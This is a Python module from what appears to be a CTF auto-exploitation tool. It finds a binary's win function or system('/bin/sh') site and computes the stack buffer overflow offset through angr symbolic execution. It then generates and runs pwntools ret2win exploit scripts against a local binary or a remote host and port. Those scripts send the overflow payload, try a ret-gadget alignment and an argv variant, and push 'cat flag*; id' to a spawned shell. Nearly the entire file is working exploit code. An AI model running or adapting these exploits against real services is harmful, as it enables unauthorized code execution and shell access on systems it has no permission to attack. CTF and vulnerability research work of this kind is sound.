from __future__ import annotations

import struct
import textwrap
import time
from dataclasses import dataclass, field
from pathlib import Path

from triage_web.analysis import (
    build_known_calls,
    find_win_functions,
    has_win_name,
    overflow_sites,
)
from triage_web.autopwn.remote_session import RemoteSession, ShellFlagResult, pop_shell_and_read_flag
from triage_web.autopwn.runner import extract_flags, run_script, target_kind
from triage_web.engine import Disassembler
from triage_web.loader import BinaryLoader

try:
    import angr

    try:
        import claripy
    except ImportError:
        claripy = angr.claripy

    HAS_ANGR = True
except ImportError:  # pragma: no cover
    HAS_ANGR = False


@dataclass
class Ret2WinResult:
    ok: bool
    flag: str | None = None
    win: str | None = None
    win_addr: int | None = None
    offset: int | None = None
    script: str = ""
    stdout: bytes = b""
    reason: str = ""
    log: list[str] = field(default_factory=list)


def solve_ret2win(
    path: str,
    *,
    win: str | int | None = None,
    offset: int | None = None,
    host: str = "127.0.0.1",
    port: int | None = None,
    timeout: float = 90.0,
    server_cmd: str | None = None,
) -> Ret2WinResult:
    ldr = BinaryLoader(path)
    log: list[str] = []
    try:
        info = ldr.get_info()
        disasm = _mk_disasm(info)
        win_name, win_addr = _pick_win(ldr, disasm, win)
        if win_addr is None:
            return Ret2WinResult(False, reason='no win function / system("/bin/sh") site found', log=log)
        log.append(f"win target: {win_name} @ {win_addr:#x}")

        if offset is None:
            offset = _find_offset(path, ldr, disasm, log)
        if offset is None:
            return Ret2WinResult(
                False, win=win_name, win_addr=win_addr, reason="could not determine the overflow offset", log=log
            )
        log.append(f"overflow offset: {offset}")

        script = _emit_script(str(Path(path).resolve()), info, win_addr, offset, host, port)
        result = Ret2WinResult(ok=False, win=win_name, win_addr=win_addr, offset=offset, script=script, log=log)

        if info["arch"] in ("x86", "x86_64") and target_kind(path) == "elf":
            if port is not None and server_cmd is not None:
                proc = run_script(script, timeout=timeout, server_cmd=server_cmd, server_port=port)
            else:
                proc = run_script(script, timeout=timeout)
            result.stdout = proc.stdout + proc.stderr
            flags = extract_flags(result.stdout)
            if flags:
                result.ok, result.flag = True, flags[0]
            elif not proc.runnable:
                result.reason = f"generated the exploit but cannot run it here: {proc.text.strip()[:200]}"
            elif port is not None:
                result.reason = f"connected to {host}:{port} but the exploit produced no flag (rc={proc.returncode})"
            else:
                result.reason = f"exploit ran but produced no flag (rc={proc.returncode}); output:\n{proc.text[:400]}"
            # The pwntools script already ran once against the endpoint (proc
            # above); if it did not come back with a flag, replay the payload
            # through an interactive session so a live shell banner plus
            # follow-up reads get a chance to surface it.
            if port is not None and server_cmd is None and not result.ok and proc.runnable:
                replay_budget = min(10.0, max(4.0, timeout * 0.2))
                replay = _replay_and_read_flag(host, port, offset, win_addr, info["bits"], timeout=replay_budget)
                result.log.append(f"session replay: {replay.reason or 'collected a flag'}")
                if replay.ok and replay.flag:
                    result.ok, result.flag = True, replay.flag
                    result.reason = f"session replay at {host}:{port} collected the remote flag"
        else:
            result.reason = f"{info['arch']} target: script generated; run it where the binary executes"
        return result
    finally:
        ldr.close()


def _replay_and_read_flag(
    host: str,
    port: int,
    offset: int,
    win_addr: int,
    bits: int,
    *,
    timeout: float = 10.0,
) -> ShellFlagResult:
    """Replay the local solve's payload against the live endpoint and let
    pop_shell_and_read_flag collect whatever a shell there prints."""
    session = RemoteSession()
    try:
        session.connect(host, port, deadline=time.monotonic() + timeout)
        session.send_line(b"A" * offset + struct.pack("<Q" if bits == 64 else "<I", win_addr))
        return pop_shell_and_read_flag(session, timeout=max(4.0, timeout - 2.0))
    except (OSError, ValueError) as exc:
        return ShellFlagResult(False, reason=f"{host}:{port}: session replay failed: {exc}")
    finally:
        session.close()


def _mk_disasm(info) -> Disassembler | None:
    try:
        return Disassembler(arch=info["arch"], bits=info["bits"])
    except Exception:  # pragma: no cover - only if capstone is missing
        return None


def _pick_win(ldr, disasm, want) -> tuple[str | None, int | None]:
    funcs = dict(ldr.get_functions())
    if isinstance(want, int):
        return (f"{want:#x}", want)
    if isinstance(want, str) and want in funcs:
        return (want, funcs[want])

    for f in find_win_functions(ldr):
        return (f["name"], int(f["address"], 16) if isinstance(f["address"], str) else f["address"])

    for name, addr in funcs.items():
        if has_win_name(name):
            return (name, addr)

    binsh = _find_binsh(ldr)
    if binsh is not None and "system" in {i["name"].split("@")[0] for i in ldr.get_imports()}:
        return ('system("/bin/sh")', binsh)
    return (None, None)


def _find_binsh(ldr) -> int | None:
    raw = bytes(ldr._raw)
    idx = raw.find(b"/bin/sh\x00")
    if idx < 0:
        return None
    for s in ldr.get_sections():
        off, size = s.get("offset", -1), s.get("size", 0)
        if 0 <= off <= idx < off + size and s.get("vaddr"):
            return s["vaddr"] + (idx - off)
    return None


def _find_offset(path, ldr, disasm, log) -> int | None:
    # The symbolic probe is ground truth; the heuristic is the fallback. The
    # probe leans on angr/z3, which can abort the interpreter from native
    # code, so it ships to a child process — a hard crash there folds to
    # None and the heuristic below still answers.
    if HAS_ANGR:
        from triage_web.autopwn.registry import solver_call

        off = solver_call(
            "triage_web.autopwn.strat_ret2win:_symbolic_offset",
            None,
            budget=45.0,
            path=path,
        )
        if off is not None:
            log.append(f"offset via symbolic PC control: {off}")
            return off
        log.append("symbolic offset failed in worker; using overflow-site heuristic")
    sites = overflow_sites(ldr, disasm, build_known_calls(ldr), ldr.get_info()["bits"] == 64)
    if sites:
        est = sites[0].get("est_offset_to_ret")
        if est:
            log.append(f"offset via overflow-site heuristic: {est}")
            return int(est)
    return None


def _symbolic_offset(path: str) -> int | None:
    proj = angr.Project(path, auto_load_libs=False)
    buf = claripy.BVS("payload", 8 * 400)
    st = proj.factory.full_init_state(
        stdin=angr.SimFileStream(name="stdin", content=buf, has_end=True),
        add_options={
            angr.options.SYMBOL_FILL_UNCONSTRAINED_MEMORY,
            angr.options.SYMBOL_FILL_UNCONSTRAINED_REGISTERS,
        },
    )
    simgr = proj.factory.simulation_manager(st, save_unconstrained=True)
    for _ in range(80):
        if simgr.unconstrained or not simgr.active:
            break
        simgr.step()
    if not simgr.unconstrained:
        return None
    bad = simgr.unconstrained[0]
    want = 0x4242424242424242 if proj.arch.bits == 64 else 0x42424242
    marker = b"\x42" * (proj.arch.bits // 8)
    probe = bad.copy()
    probe.solver.add(bad.regs.pc == want)
    if not probe.solver.satisfiable():
        return None
    payload = probe.solver.eval(buf, cast_to=bytes)
    idx = payload.find(marker)
    return idx if idx >= 0 else None


def _emit_script(path: str, info, win_addr: int, offset: int, host: str = "127.0.0.1", port: int | None = None) -> str:
    arch = {"x86_64": "amd64", "x86": "i386"}.get(info["arch"], info["arch"])
    bits = info["bits"]
    need_align = bits == 64

    if port is not None:
        body = f'''
            import re, sys
            from pwn import context, remote, flat, p{bits}, ROP, ELF

            context.update(arch="{arch}", log_level="warning")
            exe = {path!r}
            HOST, PORT = {host!r}, {port}
            OFFSET, WIN = {offset}, {win_addr:#x}

            def attempt(chain):
                io = remote(HOST, PORT)
                try:
                    io.sendline(chain)
                    try:
                        io.shutdown("send")
                    except Exception:
                        pass
                    data = io.recvall(timeout=5)
                except (EOFError, OSError):
                    data = b""
                finally:
                    io.close()
                return data

            FLAG = re.compile(rb"(flag|FLAG|CTF|pico|HTB|key)\\{{|FLAG-")
            out = attempt(flat({{OFFSET: p{bits}(WIN)}}))
            if not FLAG.search(out) and {need_align}:
                try:
                    ret = ROP(ELF(exe, checksec=False)).find_gadget(["ret"])[0]
                    out += b"\\n" + attempt(flat({{OFFSET: p{bits}(ret) + p{bits}(WIN)}}))
                except Exception:
                    pass
            if not FLAG.search(out):
                io = remote(HOST, PORT)
                try:
                    io.sendline(flat({{OFFSET: p{bits}(WIN)}}))
                    io.sendline(b"cat flag* 2>/dev/null; id")
                    out += b"\\n" + io.recvall(timeout=3)
                except (EOFError, OSError):
                    pass
                finally:
                    io.close()
            sys.stdout.buffer.write(out)
        '''
        return textwrap.dedent(body).strip() + "\n"

    body = f'''
        import re, sys
        from pwn import context, process, flat, p{bits}, ROP, ELF

        context.update(arch="{arch}", log_level="warning")
        exe = {path!r}
        OFFSET, WIN = {offset}, {win_addr:#x}

        def attempt(chain):
            # A target that never reads stdin at all (e.g. its overflow comes
            # from argv instead) closes its stdin pipe almost immediately, so
            # sendline() itself can raise BrokenPipeError, not just EOFError
            # on the later read.
            p = process(exe)
            try:
                p.sendline(chain)
                try:
                    p.shutdown("send")
                except Exception:
                    pass
                data = p.recvall(timeout=5)
            except (EOFError, OSError):
                data = b""
            finally:
                p.close()
            return data

        def argv_attempt(chain):
            # Some targets only read the overflow from argv, not stdin (e.g.
            # strcpy(buf, argv[1])). A single argv element is a C string: it
            # can't carry a NUL byte, so if WIN's own bytes contain one (any
            # non-PIE address usually does, since the top bytes are zero),
            # this only writes the payload up through the last non-NUL byte
            # and relies on whatever is already on the stack past that point
            # being zero too. Best-effort, not guaranteed to fully land: an
            # audited case (samples/elf64_crackme) confirmed via gdb that
            # those untouched high bytes are real, non-zero stack contents
            # (x86-64 Linux user stacks start 0x00007fff..., not zero) -
            # there is no way to land a NUL-containing address through a
            # single argv-delivered strcpy, full stop. A target shaped like
            # that needs a different strategy entirely (angr's use_argv
            # path solves it symbolically instead of concretely - see
            # registry.py's _run_angr), not a smarter version of this
            # attempt.
            arg = chain.split(b"\\x00", 1)[0]
            p = process([exe, arg])
            try:
                data = p.recvall(timeout=5)
            except (EOFError, OSError):
                data = b""
            finally:
                p.close()
            return data

        FLAG = re.compile(rb"(flag|FLAG|CTF|pico|HTB|key)\\{{|FLAG-")
        out = attempt(flat({{OFFSET: p{bits}(WIN)}}))
        if not FLAG.search(out) and {need_align}:
            try:
                ret = ROP(ELF(exe, checksec=False)).find_gadget(["ret"])[0]
                out += b"\\n" + attempt(flat({{OFFSET: p{bits}(ret) + p{bits}(WIN)}}))
            except Exception:
                pass
        if not FLAG.search(out):
            p = process(exe)
            try:
                p.sendline(flat({{OFFSET: p{bits}(WIN)}}))
                p.sendline(b"cat flag* 2>/dev/null; id")
                out += b"\\n" + p.recvall(timeout=3)
            except (EOFError, OSError):
                pass
            finally:
                p.close()
        if not FLAG.search(out):
            try:
                out += b"\\n" + argv_attempt(flat({{OFFSET: p{bits}(WIN)}}))
            except Exception as e:
                out += f"\\n[argv attempt] {{e}}".encode()
        sys.stdout.buffer.write(out)
    '''
    return textwrap.dedent(body).strip() + "\n"
